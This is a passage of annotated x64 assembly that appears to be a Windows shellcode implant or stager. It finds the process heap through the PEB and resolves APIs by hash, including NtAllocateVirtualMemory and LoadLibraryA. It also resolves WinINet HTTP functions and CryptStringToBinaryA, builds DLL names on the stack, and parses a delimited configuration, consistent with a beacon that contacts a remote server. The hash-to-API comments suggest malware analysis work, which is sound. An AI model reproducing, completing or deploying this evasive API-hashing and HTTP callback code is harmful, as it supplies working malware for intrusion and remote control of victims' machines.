    mov r15, qword ptr [rsp + 0x40]
.L2165:
    mov rcx, qword ptr [r14 + 0x88]
.L216c:
    mov r9, qword ptr [r14 + 0x90]
.L2173:
    mov rdx, qword ptr [rsp + 0x88]
.L217b:
    test rcx, rcx
.L217e:
    je .L24a0
.L2184:
    mov r8, rdx
.L2187:
    mov rdx, r9
.L218a:
    call .L4a0
.L218f:
    mov rbx, rax
.L2192:
    test rax, rax
.L2195:
    je .L223c
.L219b:
    mov rcx, rax
.L219e:
    call .L36b0
.L21a3:
    mov edx, 8
.L21a8:
    mov rdi, rax
.L21ab:
    mov rax, qword ptr gs:[0x30]
.L21b4:
    mov rax, qword ptr [rax + 0x60]
.L21b8:
    lea r8d, [rdi + 1]
.L21bc:
    movsxd r8, r8d
.L21bf:
    mov rcx, qword ptr [rax + 0x30]
.L21c3:
    call qword ptr [r14 + 0x110]
.L21ca:
    movsxd r8, edi
.L21cd:
    mov rdx, rbx
.L21d0:
    mov rcx, rax
.L21d3:
    mov rsi, rax
.L21d6:
    call .L35d0
.L21db:
    mov r8, qword ptr [rsp + 0x88]
.L21e3:
    xor edx, edx
.L21e5:
    mov rax, qword ptr gs:[0x30]
.L21ee:
    mov rax, qword ptr [rax + 0x60]
.L21f2:
    mov rcx, qword ptr [rax + 0x30]
.L21f6:
    call qword ptr [r14 + 0x120]
.L21fd:
    mov rdx, rsi
.L2200:
    mov rcx, r14
.L2203:
    lea r8, [rsp + 0x88]
.L220b:
    mov qword ptr [rsp + 0x88], 0
.L2217:
    call .L3230
.L221c:
    mov r8, rsi
.L221f:
    xor edx, edx
.L2221:
    mov r13d, eax
.L2224:
    mov rax, qword ptr gs:[0x30]
.L222d:
    mov rax, qword ptr [rax + 0x60]
.L2231:
    mov rcx, qword ptr [rax + 0x30]
.L2235:
    call qword ptr [r14 + 0x120]
.L223c:
    mov rcx, qword ptr [rsp + 0x88]
.L2244:
    mov dword ptr [rsp + 0x20], 8
.L224c:
    mov r9, qword ptr [r14 + 0xc0]
.L2253:
    mov r8d, r13d
.L2256:
    mov rdx, rcx
.L2259:
    call .L1b0
.L225e:
    mov rax, qword ptr [rsp + 0x88]
.L2266:
    mov qword ptr [r14 + 0xc8], rax
.L226d:
    mov eax, r13d
.L2270:
    mov qword ptr [r14 + 0xd0], rax
.L2277:
    mov rcx, r12
.L227a:
    call qword ptr [r14 + 0x210]
.L2281:
    mov rcx, qword ptr [rsp + 0x48]
.L2286:
    call qword ptr [r14 + 0x210]
.L228d:
    mov rcx, qword ptr [rsp + 0x68]
.L2292:
    call qword ptr [r14 + 0x210]
.L2299:
    mov rax, qword ptr gs:[0x30]
.L22a2:
    mov rax, qword ptr [rax + 0x60]
.L22a6:
    mov r8, qword ptr [rsp + 0x90]
.L22ae:
    xor edx, edx
.L22b0:
    mov rcx, qword ptr [rax + 0x30]
.L22b4:
    call qword ptr [r14 + 0x120]
.L22bb:
    mov r8, qword ptr [rsp + 0x50]
.L22c0:
    xor edx, edx
.L22c2:
    mov rax, qword ptr gs:[0x30]
.L22cb:
    mov rax, qword ptr [rax + 0x60]
.L22cf:
    mov rcx, qword ptr [rax + 0x30]
.L22d3:
    call qword ptr [r14 + 0x120]
.L22da:
    mov r8, r15
.L22dd:
    xor edx, edx
.L22df:
    mov rax, qword ptr gs:[0x30]
.L22e8:
    mov rax, qword ptr [rax + 0x60]
.L22ec:
    mov rcx, qword ptr [rax + 0x30]
.L22f0:
    call qword ptr [r14 + 0x120]
.L22f7:
    mov r8, qword ptr [rsp + 0x58]
.L22fc:
    xor edx, edx
.L22fe:
    mov rax, qword ptr gs:[0x30]
.L2307:
    mov rax, qword ptr [rax + 0x60]
.L230b:
    mov rcx, qword ptr [rax + 0x30]
.L230f:
    call qword ptr [r14 + 0x120]
.L2316:
    lea rsp, [rbp - 0x38]
.L231a:
    pop rbx
.L231b:
    pop rsi
.L231c:
    pop rdi
.L231d:
    pop r12
.L231f:
    pop r13
.L2321:
    pop r14
.L2323:
    pop r15
.L2325:
    pop rbp
.L2326:
    ret
.L2327:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L2330:
    mov rdx, qword ptr [rsp + 0x58]
.L2335:
    mov rcx, r14
.L2338:
    mov r8d, ebx
.L233b:
    lea r9, [rsp + 0x90]
.L2343:
    lea rsi, [rsp + 0xb0]
.L234b:
    call .L34f0
.L2350:
    mov rcx, qword ptr [rsp + 0x90]
.L2358:
    jmp .L19fc
.L235d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2360:
    mov r9d, 4
.L2366:
    mov r8, rbx
.L2369:
    mov edx, 0x1f
.L236e:
    mov rcx, r12
.L2371:
    call qword ptr [r14 + 0x1e8]
.L2378:
    jmp .L1e3b
.L237d:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2380:
    mov rax, qword ptr gs:[0x30]
.L2389:
    mov rax, qword ptr [rax + 0x60]
.L238d:
    lea r8d, [rsi + rsi]
.L2391:
    mov edx, 8
.L2396:
    lea rsi, [rsp + 0xb0]
.L239e:
    mov rcx, qword ptr [rax + 0x30]
.L23a2:
    call qword ptr [r14 + 0x110]
.L23a9:
    mov byte ptr [rsp + 0xb4], 0
.L23b1:
    mov qword ptr [rsp + 0x90], rax
.L23b9:
    mov rcx, rax
.L23bc:
    mov dword ptr [rsp + 0xb0], 0x78323025   /* literal "%02x" */
.L23c7:
    test ebx, ebx
.L23c9:
    je .L19fc
.L23cf:
    lea edi, [rbx - 1]
.L23d2:
    mov r12, qword ptr [rsp + 0x58]
.L23d7:
    xor ebx, ebx
.L23d9:
    lea rsi, [rsp + 0xb0]
.L23e1:
    jmp short .L23eb
.L23e3:
    .byte 0x0f,0x1f,0x44,0x00,0x00   /* nop dword ptr [rax + rax] */
.L23e8:
    mov rbx, rax
.L23eb:
    lea rcx, [rcx + rbx*2]
.L23ef:
    movzx r8d, byte ptr [r12 + rbx]
.L23f4:
    mov rdx, rsi
.L23f7:
    call qword ptr [r14 + 0x100]
.L23fe:
    mov rcx, qword ptr [rsp + 0x90]
.L2406:
    lea rax, [rbx + 1]
.L240a:
    cmp rdi, rbx
.L240d:
    jne short .L23e8
.L240f:
    jmp .L19fc
.L2414:
    .byte 0x0f,0x1f,0x40,0x00   /* nop dword ptr [rax] */
.L2418:
    mov rdx, qword ptr [rsp + 0x58]
.L241d:
    mov rcx, r14
.L2420:
    mov r8d, ebx
.L2423:
    lea r9, [rsp + 0x90]
.L242b:
    lea rsi, [rsp + 0xb0]
.L2433:
    call .L3330
.L2438:
    mov rcx, qword ptr [rsp + 0x90]
.L2440:
    jmp .L19fc
.L2445:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2448:
    mov r13, qword ptr [rsp + 0x50]
.L244d:
    mov rbx, qword ptr [r14 + 0x1f8]
.L2454:
    mov rcx, r13
.L2457:
    call .L36b0
.L245c:
    mov r9, r13
.L245f:
    xor r8d, r8d
.L2462:
    xor edx, edx
.L2464:
    mov dword ptr [rsp + 0x20], eax
.L2468:
    mov rcx, r12
.L246b:
    call rbx
.L246d:
    jmp .L1f50
.L2472:
    .byte 0x66,0x0f,0x1f,0x44,0x00,0x00   /* nop word ptr [rax + rax] */
.L2478:
    mov rax, qword ptr gs:[0x30]
.L2481:
    mov rax, qword ptr [rax + 0x60]
.L2485:
    mov r15, qword ptr [rsp + 0x40]
.L248a:
    mov r8, rbx
.L248d:
    xor edx, edx
.L248f:
    mov rcx, qword ptr [rax + 0x30]
.L2493:
    call qword ptr [r14 + 0x120]
.L249a:
    jmp .L2165
.L249f:
    nop
.L24a0:
    test r9, r9
.L24a3:
    jne .L2184
.L24a9:
    lea r8, [rsp + 0x98]
.L24b1:
    mov rcx, r14
.L24b4:
    mov qword ptr [rsp + 0x98], 0
.L24c0:
    call .L3230
.L24c5:
    mov r8, qword ptr [rsp + 0x88]
.L24cd:
    xor edx, edx
.L24cf:
    mov r13d, eax
.L24d2:
    mov rax, qword ptr gs:[0x30]
.L24db:
    mov rax, qword ptr [rax + 0x60]
.L24df:
    mov rcx, qword ptr [rax + 0x30]
.L24e3:
    call qword ptr [r14 + 0x120]
.L24ea:
    mov rcx, qword ptr [rsp + 0x98]
.L24f2:
    mov qword ptr [rsp + 0x88], rcx
.L24fa:
    jmp .L2244
.L24ff:
    nop
.L2500:
    mov rcx, qword ptr [r14 + 0x70]
.L2504:
    mov rbx, qword ptr [r14 + 0x1e8]
.L250b:
    call .L36b0
.L2510:
    mov r8, qword ptr [r14 + 0x70]
.L2514:
    mov edx, 0x2c
.L2519:
    mov rcx, r12
.L251c:
    lea r9d, [rax + 1]
.L2520:
    call rbx
.L2522:
    jmp .L1dd7
.L2527:
    .byte 0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00   /* nop word ptr [rax + rax] */
.L2530:
    mov rcx, qword ptr [r14 + 0x68]
.L2534:
    mov rbx, qword ptr [r14 + 0x1e8]
.L253b:
    call .L36b0
.L2540:
    mov r8, qword ptr [r14 + 0x68]
.L2544:
    mov edx, 0x2b
.L2549:
    mov rcx, r12
.L254c:
    lea r9d, [rax + 1]
.L2550:
    call rbx
.L2552:
    jmp .L1d71
.L2557:
    nop
.L2558:
    nop
.L2559:
    nop
.L255a:
    nop
.L255b:
    nop
.L255c:
    nop
.L255d:
    nop
.L255e:
    nop
.L255f:
    nop
.L2560:
    push rbp
.L2561:
    mov rbp, rsp
.L2564:
    push r15
.L2566:
    mov r15d, 0x656e
.L256c:
    push r14
.L256e:
    mov r14, rcx
.L2571:
    push r13
.L2573:
    mov r13d, 0x6c6c
.L2579:
    push r12
.L257b:
    mov r12, rdx
.L257e:
    mov edx, 0x6977
.L2583:
    push rdi
.L2584:
    mov edi, 0x6c6c
.L2589:
    push rsi
.L258a:
    mov esi, 0x7079
.L258f:
    push rbx
.L2590:
    mov ebx, r8d
.L2593:
    mov r8d, 0x7263
.L2599:
    and rsp, 0xfffffffffffffff0
.L259d:
    sub rsp, 0x110
.L25a4:
    mov word ptr [rsp + 0xa4], r8w
.L25ad:
    mov r8, qword ptr [rcx + 0xd8]
.L25b4:
    mov word ptr [rsp + 0x98], dx
.L25bc:
    mov edx, 0x45fdbaf4   /* API hash 0x45fdbaf4 -> RtlExitUserThread */
.L25c1:
    call .L610
.L25c6:
    mov r8, qword ptr [r14 + 0xe0]
/* wait logic: lazy-resolve WaitForSingleObject (API hash 0x7bd7a4ab) */
.L25cd:
    mov edx, 0x7bd7a4ab   /* API hash 0x7bd7a4ab -> WaitForSingleObject */
.L25d2:
    mov rcx, r14
.L25d5:
    mov qword ptr [r14 + 0x108], rax
.L25dc:
    call .L610
.L25e1:
    mov r8, qword ptr [r14 + 0xd8]
.L25e8:
    mov edx, 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L25ed:
    mov r9d, 0x2e74
.L25f3:
    mov r10d, 0x2e32
.L25f9:
    mov r11d, 0x696e
.L25ff:
    mov rcx, r14
.L2602:
    mov word ptr [rsp + 0x9e], r9w
.L260b:
    mov word ptr [rsp + 0xaa], r10w
.L2614:
    mov word ptr [rsp + 0x9a], r11w
.L261d:
    mov word ptr [rsp + 0xa6], si
.L2625:
    mov qword ptr [r14 + 0xf0], rax
.L262c:
    mov byte ptr [rsp + 0xa0], 0x64
.L2634:
    mov byte ptr [rsp + 0xac], 0x64
.L263c:
    call .L610
.L2641:
    mov r8d, 1
.L2647:
    xor edx, edx
.L2649:
    mov rcx, rax
.L264c:
    mov qword ptr [r14 + 0x128], rax
.L2653:
    call .Ldd0
.L2658:
    mov rcx, qword ptr [r14 + 0x128]
.L265f:
    mov word ptr [r14 + 0x178], ax
.L2667:
    call .Laf0
.L266c:
    mov r8, qword ptr [r14 + 0xd8]
.L2673:
    mov rcx, r14
.L2676:
    mov edx, 0xd811ed97   /* API hash 0xd811ed97 -> RtlAllocateHeap */
.L267b:
    mov word ptr [rsp + 0xa1], di
.L2683:
    lea rdi, [rsp + 0x7c]
.L2688:
    mov word ptr [rsp + 0xad], r13w
.L2691:
    lea r13, [rsp + 0xb0]
.L2699:
    mov qword ptr [r14 + 0x188], rax
.L26a0:
    mov byte ptr [rsp + 0xa3], 0
.L26a8:
    mov byte ptr [rsp + 0xaf], 0
.L26b0:
    call .L610
.L26b5:
    mov r8, qword ptr [r14 + 0xd8]
.L26bc:
    mov edx, 0xcf5cd418   /* API hash 0xcf5cd418 -> RtlReAllocateHeap */
.L26c1:
    mov rcx, r14
.L26c4:
    mov qword ptr [r14 + 0x110], rax
.L26cb:
    call .L610
.L26d0:
    mov r8, qword ptr [r14 + 0xe0]
.L26d7:
    mov edx, 0x96846bc1   /* API hash 0x96846bc1 -> LoadLibraryA */
.L26dc:
    mov rcx, r14
.L26df:
    mov qword ptr [r14 + 0x118], rax
.L26e6:
    call .L610
.L26eb:
    mov edx, 0x3374
.L26f0:
    mov r8, rdi
.L26f3:
    mov rcx, r14
.L26f6:
    mov word ptr [rsp + 0x9c], r15w
.L26ff:
    lea r15, [rsp + 0x98]
.L2707:
    mov word ptr [rsp + 0xa8], dx
.L270f:
    mov rdx, r13
.L2712:
    mov qword ptr [r14 + 0xf8], rax
.L2719:
    mov dword ptr [rsp + 0x7c], 0
.L2721:
    mov qword ptr [rsp + 0xb0], rax
.L2729:
    mov qword ptr [rsp + 0xb8], 1
.L2735:
    mov qword ptr [rsp + 0xc0], r15
.L273d:
    call .L13c0
.L2742:
    mov r8, rdi
.L2745:
    mov rcx, r14
.L2748:
    mov rdx, r13
.L274b:
    mov qword ptr [rsp + 0xb8], 1
.L2757:
    mov rsi, rax
.L275a:
    mov rax, qword ptr [r14 + 0xf8]
.L2761:
    mov qword ptr [rsp + 0xb0], rax
.L2769:
    lea rax, [rsp + 0xa4]
.L2771:
    mov qword ptr [rsp + 0x68], rax
.L2776:
    mov qword ptr [rsp + 0xc0], rax
.L277e:
    call .L13c0
.L2783:
    mov ecx, dword ptr [rsp + 0x7c]
.L2787:
    mov rdi, rax
.L278a:
    test ecx, ecx
.L278c:
    jne short .L27aa
.L278e:
    mov rcx, r15
.L2791:
    call qword ptr [r14 + 0xf8]
.L2798:
    mov rcx, qword ptr [rsp + 0x68]
.L279d:
    mov rsi, rax
.L27a0:
    call qword ptr [r14 + 0xf8]
.L27a7:
    mov rdi, rax
.L27aa:
    mov r8, rsi
.L27ad:
    mov edx, 0x3a8271c1   /* API hash 0x3a8271c1 -> InternetOpenA */
.L27b2:
    mov rcx, r14
.L27b5:
    call .L610
.L27ba:
    mov r8, rsi
.L27bd:
    mov edx, 0x4d4b1176   /* API hash 0x4d4b1176 -> InternetConnectA */
.L27c2:
    mov rcx, r14
.L27c5:
    mov qword ptr [r14 + 0x1d0], rax
.L27cc:
    call .L610
.L27d1:
    mov r8, rsi
.L27d4:
    mov edx, 0x815d4594   /* API hash 0x815d4594 -> HttpOpenRequestA */
.L27d9:
    mov rcx, r14
.L27dc:
    mov qword ptr [r14 + 0x1d8], rax
.L27e3:
    call .L610
.L27e8:
    mov r8, rsi
.L27eb:
    mov edx, 0x4e850e9d   /* API hash 0x4e850e9d -> InternetSetOptionA */
.L27f0:
    mov rcx, r14
.L27f3:
    mov qword ptr [r14 + 0x1e0], rax
.L27fa:
    call .L610
.L27ff:
    mov r8, rsi
.L2802:
    mov edx, 0xf4bfe200   /* API hash 0xf4bfe200 -> HttpAddRequestHeadersA */
.L2807:
    mov rcx, r14
.L280a:
    mov qword ptr [r14 + 0x1e8], rax
.L2811:
    call .L610
.L2816:
    mov r8, rsi
.L2819:
    mov edx, 0xec855045   /* API hash 0xec855045 -> HttpSendRequestA */
.L281e:
    mov rcx, r14
.L2821:
    mov qword ptr [r14 + 0x1f0], rax
.L2828:
    call .L610
.L282d:
    mov r8, rsi
.L2830:
    mov edx, 0xf756e153   /* API hash 0xf756e153 -> InternetQueryDataAvailable */
.L2835:
    mov rcx, r14
.L2838:
    mov qword ptr [r14 + 0x1f8], rax
.L283f:
    call .L610
.L2844:
    mov r8, rsi
.L2847:
    mov edx, 0xb95b24   /* API hash 0x00b95b24 -> InternetReadFile */
.L284c:
    mov rcx, r14
.L284f:
    mov qword ptr [r14 + 0x200], rax
.L2856:
    call .L610
.L285b:
    mov r8, rsi
.L285e:
    mov edx, 0xce9b0ac8   /* API hash 0xce9b0ac8 -> InternetCloseHandle */
.L2863:
    mov rcx, r14
.L2866:
    mov qword ptr [r14 + 0x208], rax
.L286d:
    call .L610
.L2872:
    mov r8, rdi
.L2875:
    mov edx, 0x62cfe28a   /* API hash 0x62cfe28a -> CryptStringToBinaryA */
.L287a:
    mov rcx, r14
.L287d:
    mov qword ptr [r14 + 0x210], rax
.L2884:
    call .L610
.L2889:
    mov r8, rdi
.L288c:
    mov edx, 0xfd2d2a7   /* API hash 0x0fd2d2a7 -> CryptBinaryToStringA */
.L2891:
    mov rcx, r14
.L2894:
    mov qword ptr [r14 + 0x218], rax
.L289b:
    lea rdi, [rsp + 0x80]
.L28a3:
    call .L610
.L28a8:
    lea r8d, [rbx + 1]
.L28ac:
    mov edx, 8
.L28b1:
    mov qword ptr [r14 + 0x220], rax
.L28b8:
    mov rax, qword ptr gs:[0x30]
.L28c1:
    mov rax, qword ptr [rax + 0x60]
.L28c5:
    mov rcx, qword ptr [rax + 0x30]
.L28c9:
    call qword ptr [r14 + 0x110]
.L28d0:
    mov rcx, r12
.L28d3:
    lea r8d, [rbx - 8]
.L28d7:
    mov dword ptr [rsp + 0x20], 8
.L28df:
    mov rsi, rax
.L28e2:
    mov eax, ebx
.L28e4:
    lea rax, [r12 + rax - 8]
.L28e9:
    mov rdx, rsi
.L28ec:
    mov r9, rax
.L28ef:
    mov qword ptr [rsp + 0x68], rax
.L28f4:
    call .L1b0
.L28f9:
    mov r9d, ebx
.L28fc:
    mov r8, rsi
.L28ff:
    mov rdx, rdi
.L2902:
    mov dword ptr [rsp + 0x20], 0x7c
.L290a:
    mov rcx, r14
.L290d:
    mov dword ptr [rsp + 0x80], 0
.L2918:
    call .L3a0
.L291d:
    mov r9d, ebx
.L2920:
    mov r8, rsi
.L2923:
    mov rdx, rdi
.L2926:
    mov dword ptr [rsp + 0x20], 0x7c
.L292e:
    mov rcx, r14
.L2931:
    mov qword ptr [r14 + 0x60], rax
.L2935:
    call .L3a0
.L293a:
    mov r9d, ebx
.L293d:
    mov r8, rsi
.L2940:
    mov rdx, rdi
.L2943:
    mov dword ptr [rsp + 0x20], 0x7c
.L294b:
    mov rcx, r14
.L294e:
    mov qword ptr [r14 + 0x68], rax
.L2952:
    call .L3a0
.L2957:
    mov r12, rax
.L295a:
    test rax, rax
.L295d:
    je short .L298b
.L295f:
    lea r8, [r14 + 0x70]
.L2963:
    mov rdx, rax
.L2966:
    mov rcx, r14
.L2969:
    call .L3230
.L296e:
    mov r8, r12
.L2971:
    xor edx, edx
.L2973:
    mov rax, qword ptr gs:[0x30]
.L297c:
    mov rax, qword ptr [rax + 0x60]
.L2980:
    mov rcx, qword ptr [rax + 0x30]
.L2984:
    call qword ptr [r14 + 0x120]
.L298b:
    mov r9d, ebx
.L298e:
    mov r8, rsi
.L2991:
    mov rdx, rdi
.L2994:
    mov rcx, r14
.L2997:
    mov dword ptr [rsp + 0x20], 0x7c
.L299f:
    call .L3a0
.L29a4:
    mov r15, rax
.L29a7:
    test rax, rax
.L29aa:
    je short .L29bb
.L29ac:
    lea r8, [r14 + 0x78]
.L29b0:
    mov rdx, rax
.L29b3:
    mov rcx, r14
.L29b6:
    call .L3230
.L29bb:
    mov r9d, ebx
.L29be:
    mov r8, rsi
.L29c1:
    mov rdx, rdi
.L29c4:
    mov rcx, r14
.L29c7:
    mov dword ptr [rsp + 0x20], 0x7c
.L29cf:
    call .L3a0
.L29d4:
    mov qword ptr [rsp + 0x60], rax
.L29d9:
    test rax, rax
.L29dc:
    je short .L29f0
.L29de:
    lea r8, [r14 + 0x80]
.L29e5:
    mov rdx, rax
.L29e8:
    mov rcx, r14
.L29eb:
    call .L3230
.L29f0:
    mov r9d, ebx
.L29f3:
    mov r8, rsi
.L29f6:
    mov rdx, rdi
.L29f9:
    mov rcx, r14
.L29fc:
    mov dword ptr [rsp + 0x20], 0x7c
.L2a04:
    call .L3a0
.L2a09:
    mov r13, rax
.L2a0c:
    test rax, rax
.L2a0f:
    je short .L2a23
.L2a11:
    lea r8, [r14 + 0x88]
.L2a18:
    mov rdx, rax
.L2a1b:
    mov rcx, r14
.L2a1e:
    call .L3230
.L2a23:
    mov r9d, ebx
.L2a26:
    mov r8, rsi
.L2a29:
    mov rdx, rdi
.L2a2c:
    mov rcx, r14
.L2a2f:
    mov dword ptr [rsp + 0x20], 0x7c
.L2a37:
    call .L3a0
.L2a3c:
    mov qword ptr [rsp + 0x58], rax
.L2a41:
    test rax, rax
.L2a44:
    je short .L2a58
.L2a46:
    lea r8, [r14 + 0x90]
.L2a4d:
    mov rdx, rax
.L2a50:
    mov rcx, r14
.L2a53:
    call .L3230
.L2a58:
    mov r9d, ebx
.L2a5b:
    mov r8, rsi
.L2a5e:
    mov rdx, rdi
.L2a61:
    mov rcx, r14
.L2a64:
    mov dword ptr [rsp + 0x20], 0x7c
.L2a6c:
    call .L3a0
.L2a71:
    mov rcx, rax
.L2a74:
    call .L31f0
.L2a79:
    mov r9d, ebx
.L2a7c:
    mov r8, rsi
.L2a7f:
    mov rdx, rdi
.L2a82:
    mov dword ptr [rsp + 0x20], 0x7c
.L2a8a:
    mov rcx, r14
.L2a8d:
    mov dword ptr [r14 + 0xac], eax
.L2a94:
    call .L3a0
.L2a99:
    mov rcx, rax
.L2a9c:
    mov qword ptr [rsp + 0x50], rax
.L2aa1:
    call .L31f0
.L2aa6:
    mov r9d, ebx
.L2aa9:
    mov r8, rsi
.L2aac:
    mov rdx, rdi
.L2aaf:
    mov dword ptr [rsp + 0x20], 0x7c
.L2ab7:
    mov rcx, r14
.L2aba:
    mov dword ptr [r14 + 0xa8], eax
.L2ac1:
    call .L3a0
.L2ac6:
    mov r9d, ebx
.L2ac9:
    mov r8, rsi
.L2acc:
    mov rdx, rdi
.L2acf:
    mov dword ptr [rsp + 0x20], 0x7c
.L2ad7:
    mov rcx, r14
.L2ada:
    mov qword ptr [r14], rax
.L2add:
    call .L3a0
.L2ae2:
    mov rcx, rax
.L2ae5:
    mov qword ptr [rsp + 0x48], rax
.L2aea:
    call .L31f0
.L2aef:
    mov r9d, ebx
.L2af2:
    mov r8, rsi
.L2af5:
    mov rdx, rdi
.L2af8:
    mov dword ptr [rsp + 0x20], 0x7c
.L2b00:
    mov rcx, r14
.L2b03:
    mov dword ptr [r14 + 0xa4], eax
.L2b0a:
    call .L3a0
.L2b0f:
    mov r9d, ebx
.L2b12:
    mov r8, rsi
.L2b15:
    mov rdx, rdi
.L2b18:
    mov dword ptr [rsp + 0x20], 0x7c
.L2b20:
    mov rcx, r14
.L2b23:
    mov qword ptr [r14 + 0xb8], rax
.L2b2a:
    call .L3a0
.L2b2f:
    mov r9d, ebx
.L2b32:
    mov r8, rsi
.L2b35:
    mov rdx, rdi
.L2b38:
    mov dword ptr [rsp + 0x20], 0x7c
.L2b40:
    mov rcx, r14
.L2b43:
    mov qword ptr [r14 + 0xb0], rax
.L2b4a:
    call .L3a0
.L2b4f:
    mov r9d, ebx
.L2b52:
    mov r8, rsi
.L2b55:
    mov rdx, rdi
.L2b58:
    mov dword ptr [rsp + 0x20], 0x7c
.L2b60:
    mov rcx, r14
.L2b63:
    mov qword ptr [r14 + 0x98], rax
.L2b6a:
    call .L3a0
.L2b6f:
    mov qword ptr [r14 + 8], rax
.L2b73:
    jmp short .L2bca
.L2b75:
    .byte 0x0f,0x1f,0x00   /* nop dword ptr [rax] */
.L2b78:
    movsxd rax, dword ptr [r14 + 0xa0]
.L2b7f:
    mov rdx, r12
.L2b82:
    mov rcx, r14
.L2b85:
    lea r8, [r14 + rax*8 + 0x10]
.L2b8a:
    call .L3230
.L2b8f:
    xor edx, edx
.L2b91:
    mov r8, r12
.L2b94:
    mov rax, qword ptr gs:[0x30]
.L2b9d:
    mov rax, qword ptr [rax + 0x60]
.L2ba1:
    mov rcx, qword ptr [rax + 0x30]
.L2ba5:
    call qword ptr [r14 + 0x120]
.L2bac:
    movsxd rdx, dword ptr [r14 + 0xa0]
.L2bb3:
    mov rax, rdx
.L2bb6:
    mov rdx, qword ptr [r14 + rdx*8 + 0x10]
.L2bbb:
    cmp byte ptr [rdx], 0x7c
.L2bbe:
    je short .L2c08
.L2bc0:
    add eax, 1
.L2bc3:
    mov dword ptr [r14 + 0xa0], eax
.L2bca:
    mov r9d, ebx
.L2bcd:
    mov r8, rsi
.L2bd0:
    mov rdx, rdi
.L2bd3:
    mov rcx, r14
.L2bd6:
    mov dword ptr [rsp + 0x20], 0x2c
.L2bde:
    call .L3a0
.L2be3:
    mov r12, rax
.L2be6:
    test rax, rax
.L2be9:
    jne short .L2b78
.L2beb:
    mov eax, dword ptr [r14 + 0xa0]
.L2bf2:
    sub eax, 1
.L2bf5:
    cdqe
.L2bf7:
    mov rbx, qword ptr [r14 + rax*8 + 0x10]
.L2bfc:
    mov rcx, rbx
.L2bff:
    call .L36b0
.L2c04:
    mov byte ptr [rbx + rax], 0
.L2c08:
    mov rax, qword ptr [rsp + 0x68]
.L2c0d:
    mov rcx, r14
.L2c10:
    mov qword ptr [r14 + 0xc0], rax
.L2c17:
    call .L1880
.L2c1c:
    xor edx, edx
.L2c1e:
    mov r8, qword ptr [r14 + 0x60]
.L2c22:
    mov rax, qword ptr gs:[0x30]
.L2c2b:
    mov rax, qword ptr [rax + 0x60]
.L2c2f:
    mov rcx, qword ptr [rax + 0x30]
.L2c33:
    call qword ptr [r14 + 0x120]
.L2c3a:
    xor edx, edx
.L2c3c:
    mov r8, qword ptr [r14 + 0x68]
.L2c40:
    mov rax, qword ptr gs:[0x30]
.L2c49:
    mov rax, qword ptr [rax + 0x60]
.L2c4d:
    mov rcx, qword ptr [rax + 0x30]
.L2c51:
    call qword ptr [r14 + 0x120]
.L2c58:
    xor edx, edx
.L2c5a:
    mov r8, qword ptr [r14 + 0x70]
.L2c5e:
    mov rax, qword ptr gs:[0x30]
.L2c67:
    mov rax, qword ptr [rax + 0x60]
.L2c6b:
    mov rcx, qword ptr [rax + 0x30]
.L2c6f:
    call qword ptr [r14 + 0x120]
.L2c76:
    xor edx, edx
.L2c78:
    mov r8, qword ptr [r14 + 0x78]
.L2c7c:
    mov rax, qword ptr gs:[0x30]
.L2c85:
    mov rax, qword ptr [rax + 0x60]
.L2c89:
    mov rcx, qword ptr [rax + 0x30]
.L2c8d:
    call qword ptr [r14 + 0x120]
.L2c94:
    xor edx, edx
.L2c96:
    mov r8, qword ptr [r14 + 0x80]
.L2c9d:
    mov rax, qword ptr gs:[0x30]
.L2ca6:
    mov rax, qword ptr [rax + 0x60]
.L2caa:
    mov rcx, qword ptr [rax + 0x30]
.L2cae:
    call qword ptr [r14 + 0x120]
.L2cb5:
    xor edx, edx
.L2cb7:
    mov r8, qword ptr [r14 + 0x88]
.L2cbe:
    mov rax, qword ptr gs:[0x30]
.L2cc7:
    mov rax, qword ptr [rax + 0x60]
.L2ccb:
    mov rcx, qword ptr [rax + 0x30]
.L2ccf:
    call qword ptr [r14 + 0x120]
.L2cd6:
    xor edx, edx
.L2cd8:
    mov r8, qword ptr [r14 + 0x90]
.L2cdf:
    mov rax, qword ptr gs:[0x30]
.L2ce8:
    mov rax, qword ptr [rax + 0x60]
.L2cec:
    mov rcx, qword ptr [rax + 0x30]
.L2cf0:
    call qword ptr [r14 + 0x120]
.L2cf7:
    xor edx, edx
.L2cf9:
    mov r8, qword ptr [rsp + 0x50]
.L2cfe:
    mov rax, qword ptr gs:[0x30]
.L2d07:
    mov rax, qword ptr [rax + 0x60]
.L2d0b:
    mov rcx, qword ptr [rax + 0x30]
.L2d0f:
    call qword ptr [r14 + 0x120]
.L2d16:
    xor edx, edx
.L2d18:
    mov r8, qword ptr [r14]
.L2d1b:
    mov rax, qword ptr gs:[0x30]
.L2d24:
    mov rax, qword ptr [rax + 0x60]
.L2d28:
    mov rcx, qword ptr [rax + 0x30]
.L2d2c:
    call qword ptr [r14 + 0x120]
.L2d33:
    mov r8, qword ptr [rsp + 0x48]
.L2d38:
    xor edx, edx
.L2d3a:
    mov rax, qword ptr gs:[0x30]
.L2d43:
    mov rax, qword ptr [rax + 0x60]
.L2d47:
    mov rcx, qword ptr [rax + 0x30]
.L2d4b:
    call qword ptr [r14 + 0x120]
.L2d52:
    mov r8, qword ptr [r14 + 0xb8]
.L2d59:
    mov rax, qword ptr gs:[0x30]
.L2d62:
    mov rax, qword ptr [rax + 0x60]
.L2d66:
    xor edx, edx
.L2d68:
    mov rcx, qword ptr [rax + 0x30]
.L2d6c:
    call qword ptr [r14 + 0x120]
.L2d73:
    mov r8, qword ptr [r14 + 0xb0]
.L2d7a:
    xor edx, edx
.L2d7c:
    mov rax, qword ptr gs:[0x30]
.L2d85:
    mov rax, qword ptr [rax + 0x60]
.L2d89:
    mov rcx, qword ptr [rax + 0x30]
.L2d8d:
    call qword ptr [r14 + 0x120]
.L2d94:
    mov r8, qword ptr [r14 + 0x98]
.L2d9b:
    xor edx, edx
.L2d9d:
    mov rax, qword ptr gs:[0x30]
.L2da6:
    mov rax, qword ptr [rax + 0x60]
.L2daa:
    mov rcx, qword ptr [rax + 0x30]
.L2dae:
    call qword ptr [r14 + 0x120]
.L2db5:
    mov r8, qword ptr [r14 + 8]
.L2db9:
    xor edx, edx
.L2dbb:
    mov rax, qword ptr gs:[0x30]
.L2dc4:
    mov rax, qword ptr [rax + 0x60]
